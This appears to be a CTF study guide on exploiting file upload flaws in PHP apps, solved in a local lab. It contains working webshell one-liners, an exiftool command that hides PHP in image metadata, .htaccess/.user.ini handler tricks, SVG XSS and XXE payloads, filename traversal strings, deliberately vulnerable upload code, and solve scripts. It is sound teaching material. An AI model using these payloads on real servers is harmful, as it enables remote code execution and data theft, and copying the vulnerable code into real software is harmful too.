# File Upload Vulnerabilities

> **Category:** Web · Server-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s19_upload.py` (verified ✔, real PHP 8.3)
> **Related:** [16 LFI](../../challenge-types/local-file-inclusion/README.md) · [18 Path traversal](../../challenge-types/path-traversal/README.md) · [11 Stored XSS](../../challenge-types/stored-xss/README.md) · [22 XXE](../../challenge-types/xml-external-entity-injection/README.md)
> **Practice first:** exercise W19 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** An upload feature lets you store a file that the server later **executes** (webshell), **renders** (HTML/SVG → XSS), **parses** (XML/DOCX → XXE, images → ImageMagick bugs, archives → zip-slip), or **writes to a path you choose** (traversal in filename).
- **Objective:** Usually RCE through a webshell; otherwise XSS, XXE or overwriting files.
- **Concepts:** How the server decides whether to execute a file (extension → handler mapping); what validation checks (extension, MIME, magic bytes, size, image parsing); where files land and whether you can reach them.
- **Why organisers use it:** Every check can be bypassed individually, so the challenge tests systematic filter mapping.
- **Difficulty:** Beginner (no checks) to Advanced (polyglots, race conditions, server config tricks).

## Recognition
- **Descriptions:** "Upload your avatar", "Only images are allowed", "We check file types carefully", "Submit your resume (PDF)".
- **Signals:** `multipart/form-data` forms; responses telling you the stored path (`/uploads/x.png`); PHP stack (`.php` pages, `X-Powered-By: PHP`).
- **Validation types and how you'll notice them:**

| Check | How it shows | Bypass family |
|---|---|---|
| Extension blacklist | "PHP files are not allowed" | alternative extensions: `.phtml .php5 .php7 .phar .pht .phps .PHP`, `.inc` |
| Extension whitelist | "only .png/.jpg" | double extension `x.php.png` (Apache AddHandler quirk), `.htaccess` upload, LFI include of the image |
| MIME type (Content-Type) | "Only images allowed" | it's client-supplied: set `image/png` |
| Magic bytes | "not a valid image" | prepend `GIF89a;` or a real PNG header to your code (polyglot) |
| Image re-processing | metadata stripped, file rewritten | payload in a chunk that survives (IDAT tricks), or target LFI |
| Random rename | `/uploads/9f2c….png` | path is returned or predictable; combine with LFI |

## Prerequisites
- **Essential:** The web server executes a file based on **configuration**, typically extension → handler (Apache `AddHandler`/`SetHandler`, nginx `location ~ \.php$` → PHP-FPM). The upload is dangerous only if it lands where that mapping applies **and** has a mapped extension.
- **Helpful:** `.htaccess` (Apache, if `AllowOverride`) can map any extension to PHP: `AddType application/x-httpd-php .png`. `.user.ini` (PHP-FPM) can set `auto_prepend_file=x.png`.
- **Advanced:** Race conditions (file executed before an async validator deletes it); filename traversal (`../../`); ImageMagick/Ghostscript CVEs; SVG XSS; XXE in DOCX/XLSX/SVG.

## Tools
| Tool | Use | Command |
|---|---|---|
| curl `-F` | Control filename and MIME exactly | `curl -F 'avatar=@shell.php;filename=shell.phtml;type=image/png' http://t/upload.php` |
| Burp Repeater | Edit multipart bodies by hand | change `filename=` and `Content-Type:` lines |
| Python requests | Script the extension sweep | `files={"avatar": (name, data, ctype)}` |
| exiftool | Hide PHP in image metadata | `exiftool -Comment='<?php system($_GET["c"]); ?>' x.jpg` |

### Scripts and automation
- **Extension sweep** (adapt URL/field/fetch path):
  ```python
  import requests
  EXT = ["php","phtml","php3","php4","php5","php7","pht","phar","phps","PHP","pHp","php.jpg","php.png","inc"]
  code = b"GIF89a;<?php echo 'EXEC-'.(7*6); ?>"
  for e in EXT:
      up = requests.post(URL, files={"avatar": (f"t.{e}", code, "image/gif")})
      got = requests.get(f"{BASE}/uploads/t.{e}")
      print(f"{e:8} up={up.status_code} fetch={got.status_code} exec={'EXEC-42' in got.text}")
  ```
- **Minimal webshells** (lab/CTF use only): `<?php system($_GET['c']); ?>` · no-`system` fallback: `<?php echo file_get_contents($_GET['f']); ?>`.

## Solving workflow
1. **Upload a legitimate file** and note the response (stored path? renamed?) and where it's served.
2. **Map validation one variable at a time** (the key skill):
   - PHP code + `.php` + `image/png` → rejected *why*?
   - harmless text + `.txt` + `text/plain` → MIME check?
   - harmless text + `.txt` + `image/png` → accepted? Then MIME is the only content check.
   - add `GIF89a;` → magic-byte check?
3. **Try executable extensions the filter missed** (list in B). For each, upload and then **fetch the stored file**: does the code run or does it download as text?
4. **If nothing executes:** upload `.htaccess`/`.user.ini` (Apache/PHP-FPM); or keep the image and include it via LFI ([16](../../challenge-types/local-file-inclusion/README.md)); or pivot to XSS (`.html`, `.svg`) or XXE (`.svg`, `.docx`).
5. **With code execution:** list files and read the flag (`?c=cat /flag*`).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Upload an avatar. PHP files are blocked and we only accept image types."* Target: `http://localhost:5007/upload.php`. (The lab's PHP router mimics the common Apache config `AddHandler application/x-httpd-php .php .phtml .php5`.)

**Vulnerable code** (`php/upload.php`):
<!-- BEGIN lab-source php/upload.php -->
_Vulnerable code: `challenges/web/scripts/lab/php/upload.php`_

```php
<?php
// 19 FILE UPLOAD: avatar upload with two weak checks.
//   1. blacklist: rejects names ending in ".php"
//   2. trusts the client-supplied Content-Type
if ($_SERVER['REQUEST_METHOD'] !== 'POST' || !isset($_FILES['avatar'])) {
    echo '<form method="post" enctype="multipart/form-data"><input type="file" name="avatar"><button>Upload</button></form>';
    exit;
}
$f = $_FILES['avatar'];
$name = basename($f['name']);
if (preg_match('/\.php$/i', $name)) { http_response_code(400); exit("PHP files are not allowed\n"); }
if (!in_array($f['type'], ['image/png', 'image/jpeg', 'image/gif'])) { http_response_code(400); exit("Only images allowed\n"); }
move_uploaded_file($f['tmp_name'], __DIR__ . '/uploads/' . $name);
echo "Uploaded to /uploads/$name\n";
```
<!-- END lab-source php/upload.php -->

**Solve script:**
<!-- BEGIN demo-code s19 -->
_File: `challenges/web/scripts/lab/solves/s19_upload.py`_

```python
"""19 File upload: bypass an extension blacklist and a client-trusted Content-Type check."""
import requests
from common import PHP, step, show, find_flag, done

URL = f"{PHP}/upload.php"
SHELL = b"<?php echo file_get_contents(__DIR__ . '/../upload_flag.txt'); ?>"


def up(name, ctype, data=SHELL):
    r = requests.post(URL, files={"avatar": (name, data, ctype)})
    return r.status_code, r.text.strip()


step("Map the filters one variable at a time")
show("shell.php  image/png", up("shell.php", "image/png"))
show("shell.txt  text/plain", up("shell.txt", "text/plain"))
show("shell.txt  image/png", up("shell.txt", "image/png"))
step("Extension blacklist + client-supplied MIME. Try alternative PHP extensions")
flag = None
for ext in ["phtml", "php5", "PHP", "php.jpg"]:
    code, body = up(f"shell.{ext}", "image/png")
    r = requests.get(f"{PHP}/uploads/shell.{ext}")
    print(f"    .{ext:8} upload={code}  fetch={r.status_code}  body={r.text.strip()[:60]!r}")
    if find_flag(r.text):
        flag = find_flag(r.text)
        break
done(flag)
```
<!-- END demo-code s19 -->

**Actual output:**
<!-- BEGIN demo-output s19 -->
```text
$ python3 solves/s19_upload.py
[*] Map the filters one variable at a time
    shell.php  image/png: (400, 'PHP files are not allowed')
    shell.txt  text/plain: (400, 'Only images allowed')
    shell.txt  image/png: (200, 'Uploaded to /uploads/shell.txt')
[*] Extension blacklist + client-supplied MIME. Try alternative PHP extensions
    .phtml    upload=200  fetch=200  body='FLAG{phtml_is_still_php}'
[+] FLAG: FLAG{phtml_is_still_php}
```
<!-- END demo-output s19 -->

**Interpretation:** Filter mapping: `.php` is blocked by extension; `text/plain` is blocked by MIME; `.txt` with `image/png` is **accepted**, so the content check is only the client-supplied Content-Type. The first alternative extension tried, `.phtml`, uploaded **and executed** when fetched, returning the flag.

**Why it works:** The blacklist knew one PHP extension, but the server executes several. Content-Type is chosen by the client and proves nothing. Safe designs rename to a random name with a fixed safe extension, store outside the web root, and serve with `Content-Disposition: attachment`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s19 -->
_File: `challenges/web/scripts/lab/solves/s19_upload.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 19 File upload from a Kali terminal: curl -F lets you choose the filename and the Content-Type independently.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
P=http://localhost:5007
echo "<?php echo file_get_contents(__DIR__ . '/../upload_flag.txt'); ?>" > /tmp/wk/shell.php
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.php;type=image/png' $P/upload.php; echo "   <- .php"
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.phtml;type=text/plain' $P/upload.php; echo "   <- text/plain"
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.phtml;type=image/png' $P/upload.php; echo "   <- .phtml + image/png"
curl -s $P/uploads/shell.phtml | tee /tmp/wk/w19; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w19 | head -1)"
```
<!-- END demo-kali s19 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s19 -->
```text
$ bash solves/s19_upload.sh
PHP files are not allowed
   <- .php
Only images allowed
   <- text/plain
Uploaded to /uploads/shell.phtml
   <- .phtml + image/png
FLAG{phtml_is_still_php}

[+] FLAG: FLAG{phtml_is_still_php}
```
<!-- END demo-kali-output s19 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Uploading a full webshell first:** if it fails you don't know which check stopped it. Map checks with harmless content first.
- **Not fetching the uploaded file:** "upload succeeded" ≠ "code executes". The response to the GET tells you.
- **Assuming the stored name equals the uploaded name:** read the response, or find the path via other pages.
- **Code shown as text:** that extension isn't mapped to PHP here. Keep trying, or use `.htaccess`.
- **Dead end:** files renamed to random `.png`, stored outside the web root, served as downloads. Look for an LFI to include them, or parsing bugs (XXE, ImageMagick).

### Advanced techniques and variations
- **`.htaccess` trick:** upload `.htaccess` containing `AddType application/x-httpd-php .png`, then upload `shell.png`.
- **Polyglots:** valid PNG/JPEG + PHP that survives `getimagesize()`; for strict re-encoding, payloads embedded in compressed IDAT data.
- **Race window:** spam GET requests for the uploaded file while uploading; the file may execute before deletion ([30](../../challenge-types/race-conditions/README.md)).
- **SVG:** `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>` for stored XSS; `<!DOCTYPE … SYSTEM "file:///etc/passwd">` for XXE.
- **Filename injection:** `filename="../../var/www/html/x.php"` (traversal), or `filename="x.php%00.png"` on old stacks.

## Quick reference
| | |
|---|---|
| **Recognise** | upload form; "only images"; PHP stack |
| **First 3 actions** | upload legit file & find its URL · map checks one variable at a time · try alt extensions and *fetch* each |
| **Tools** | curl `-F 'f=@x;filename=…;type=…'`, Burp, requests sweep |
| **Key payloads** | `shell.phtml` + `image/png` · `GIF89a;<?php system($_GET['c']);?>` · `.htaccess` AddType · SVG onload |
| **Next steps** | RCE → read flag · no exec → LFI include / XSS / XXE |
| **Pitfalls** | not fetching the upload, testing many variables at once, ignoring rename |
